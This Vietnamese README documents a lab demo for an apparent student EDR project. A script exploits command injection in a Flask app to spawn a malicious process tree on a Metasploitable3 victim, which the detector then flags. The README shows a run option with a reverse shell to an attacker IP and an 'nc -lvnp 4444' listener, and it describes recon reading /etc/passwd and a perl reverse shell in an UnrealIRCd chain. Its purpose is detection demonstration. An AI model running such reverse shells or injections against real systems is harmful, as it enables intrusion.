# Demo cây tiến trình tấn công (LARP EDR)

Có hai thứ ở đây:

| File | Dùng để làm gì |
|---|---|
| **[`../../scripts/victim_demo_spawn.sh`](../../../scripts/victim_demo_spawn.sh)** | **Demo THẬT.** Chạy trên máy nạn nhân, sinh cây tiến trình tấn công thật để LARP EDR bắt và hiện lên tab Cây tiến trình. |
| [`process_tree_demo.html`](process_tree_demo.html) | Minh họa ngoại tuyến (không cần hệ thống chạy) — dùng khi không tiện bật cả lab. |

## A. Demo thật — `scripts/victim_demo_spawn.sh`

Chạy **ngay trên máy nạn nhân** (Metasploitable3, máy bạn toàn quyền làm chủ). Script gọi lỗ hổng chèn lệnh ở `/ping` của ứng dụng Flask qua localhost, khiến **chính tiến trình web thật** sinh ra chuỗi:

```
flask → sh → python3 /tmp/uploads/backdoor.py → bash → (id, whoami, uname -a, hostname, cat /etc/passwd, …)
```

Agent chụp cây này, Detection Engine gắn cờ (`web_spawned_shell`, `uploaded_file_execution`), và tab **Cây tiến trình** hiện đúng lineage với node độc hại viền đỏ.

```bash
# trên máy nạn nhân:
sudo bash scripts/victim_demo_spawn.sh                       # chuỗi web (mặc định)
ATTACKER=192.168.0.128 sudo bash scripts/victim_demo_spawn.sh  # + reverse shell ra máy tấn công
DO_IRCD=1 sudo bash scripts/victim_demo_spawn.sh             # + chuỗi UnrealIRCd (KB2): ircd → sh → …
HOLD=120 sudo bash scripts/victim_demo_spawn.sh              # giữ chuỗi sống 120s cho dễ thao tác
```

Biến môi trường: `WEB_PORT` (mặc định 5000), `WEB_USER`/`WEB_PASS` (admin/admin123), `RS_PORT` (4444), `IRC_PORT` (6667), `HOLD` (90s). Chuỗi chỉ chạy recon vô hại rồi tự thoát; file backdoor demo tự xóa khi xong. Nếu bật reverse shell, mở listener ở máy tấn công trước: `nc -lvnp 4444`.

Trên Dashboard: **Process & Root Cause Analysis** → chọn agent `metasploitable3-ub1404` → tab **All Processes** để xem cây mọc ra; và tab **Phân tích AI / Trợ lý ứng phó** của sự cố "Web Application Compromise" vừa tạo.

## B. Minh họa ngoại tuyến — `process_tree_demo.html`

File **độc lập, chạy ngoại tuyến** (không cần server, không cần mạng — đã nhúng sẵn `cytoscape` + `cytoscape-dagre`). Mở trực tiếp bằng trình duyệt:

```bash
xdg-open docs/bao-ve/demo/process_tree_demo.html      # Linux
# hoặc kéo-thả file vào trình duyệt
```

## Dùng khi bảo vệ

- **▶ Phát** — chạy lại chuỗi tấn công theo thời gian: từng tiến trình **được sinh ra** lần lượt, kèm mốc thời gian và mô tả ở góc trên.
- **⏭ Bước** — tua từng bước một (tiện khi vừa nói vừa chỉ).
- **↻ Lại** — quay về trạng thái ban đầu (chỉ còn các dịch vụ nền).
- Cuộn để phóng to/thu nhỏ, kéo nền để di chuyển, **chạm vào một node** để xem dòng lệnh đầy đủ, người dùng (root/www-data) và luật phát hiện đã gắn cờ.
- `#final` ở cuối URL hiện ngay toàn bộ cây (dùng để chụp ảnh).

## Kịch bản (dựng lại từ sự cố thật trong lab)

Hai chuỗi tấn công hội tụ trên cùng một máy:

1. **Xâm nhập ứng dụng web → reverse shell:**
   `apache2` → `sh` (tiêm lệnh qua `/ping`) → `python3 backdoor.py` (chạy file upload bằng root) → `bash` (reverse shell) → `id`, `whoami`.
2. **UnrealIRCd backdoor (KB2):**
   `ircd` → `dash` (sh) → `perl` (reverse shell → `192.168.0.1:4445`) → `id`.

Node đỏ (viền dày + quầng đỏ + biểu tượng cảnh báo) là tiến trình bị **luật phát hiện gắn cờ** (`web_spawned_shell`, `uploaded_file_execution`, `reverse_shell`, luật KB2 "Webshell Detection on Linux"). Cạnh đỏ cho thấy quan hệ **cha sinh con** dẫn tới tiến trình độc hại.

## Ảnh tĩnh (đưa vào báo cáo)

- [`../images/process_tree_demo.png`](../images/process_tree_demo.png) — toàn bộ cây tấn công.
- [`../images/process_graph_full.png`](../images/process_graph_full.png) — component `ProcessGraph` trong Dashboard (đủ nhánh).
- [`../images/process_graph_collapsed.png`](../images/process_graph_collapsed.png) — trạng thái thu gọn + vòng tiêu điểm (focus) màu xanh.

> Demo này dùng **cùng kiểu vẽ** với component thật `frontend/src/components/process/ProcessGraph.jsx` (trang Process và mini-tree trong chi tiết sự cố), nên hình ảnh khớp với sản phẩm chạy thật.
